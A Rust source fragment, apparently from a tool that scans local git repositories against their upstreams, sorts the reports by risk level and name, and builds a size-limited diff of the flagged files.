            .par_iter()
            .map(|r| scanner::scan_repo(r, opts))
            .collect()
    });

    reports.sort_by(|a, b| {
        let rank = |lvl: RiskLevel| match lvl {
            RiskLevel::Red => 0,
            RiskLevel::Error => 1,
            RiskLevel::Yellow => 2,
            RiskLevel::Green => 3,
            RiskLevel::UpToDate => 4,
        };
        rank(a.risk)
            .cmp(&rank(b.risk))
            .then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    reports
}

fn build_flagged_diff(report: &RepoReport, max_chars: usize) -> Option<String> {
    let (Some(h), Some(u)) = (&report.head_sha, &report.upstream_sha) else {
        return None;
    };
    let mut files: Vec<String> = report
        .findings
        .iter()
        .filter_map(|f| f.file.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    if files.is_empty() {
        files = report
            .changed_files
            .iter()
            .take(5)
            .map(|c| c.path.clone())
            .collect();
    }
    if files.is_empty() {
        return None;
    }
    git::raw_diff_for_files(Path::new(&report.path), h, u, &files, max_chars).ok()
}
